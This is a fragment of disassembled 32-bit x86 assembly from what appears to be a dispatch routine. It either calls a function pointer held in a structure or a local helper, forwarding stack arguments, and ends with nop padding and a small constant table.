.L274d:
    test eax, eax
.L274f:
    jne short .L275d
.L2751:
    movzx eax, word ptr [ebx + 0xba]
.L2758:
    test ax, ax
.L275b:
    jne short .L2798
.L275d:
    mov eax, dword ptr [esp + 0x44]
.L2761:
    mov dword ptr [esp + 0x10], eax
.L2765:
    mov eax, dword ptr [esp + 0x40]
.L2769:
    mov dword ptr [esp + 0xc], eax
.L276d:
    mov eax, dword ptr [esp + 0x3c]
.L2771:
    mov dword ptr [esp + 8], eax
.L2775:
    mov eax, dword ptr [esp + 0x38]
.L2779:
    mov dword ptr [esp + 4], eax
.L277d:
    mov eax, dword ptr [esp + 0x34]
.L2781:
    mov dword ptr [esp], eax
.L2784:
    call dword ptr [ebx + 0xa0]
.L278a:
    sub esp, 0x14
.L278d:
    add esp, 0x28
.L2790:
    pop ebx
.L2791:
    ret
.L2792:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2798:
    mov edx, dword ptr [ebx + 0xc8]
.L279e:
    mov dword ptr [esp + 0x14], eax
.L27a2:
    mov eax, dword ptr [esp + 0x44]
.L27a6:
    mov dword ptr [esp + 0x18], edx
.L27aa:
    mov dword ptr [esp + 0x10], eax
.L27ae:
    mov eax, dword ptr [esp + 0x40]
.L27b2:
    mov dword ptr [esp + 0xc], eax
.L27b6:
    mov eax, dword ptr [esp + 0x3c]
.L27ba:
    mov dword ptr [esp + 8], eax
.L27be:
    mov eax, dword ptr [esp + 0x38]
.L27c2:
    mov dword ptr [esp + 4], eax
.L27c6:
    mov eax, dword ptr [esp + 0x34]
.L27ca:
    mov dword ptr [esp], eax
.L27cd:
    call .L11
.L27d2:
    add esp, 0x28
.L27d5:
    pop ebx
.L27d6:
    ret
.L27d7:
    nop
.L27d8:
    nop
.L27d9:
    nop
.L27da:
    nop
.L27db:
    nop
.L27dc:
    nop
.L27dd:
    nop
.L27de:
    nop
.L27df:
    nop

/* trailing constant table: 16 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00
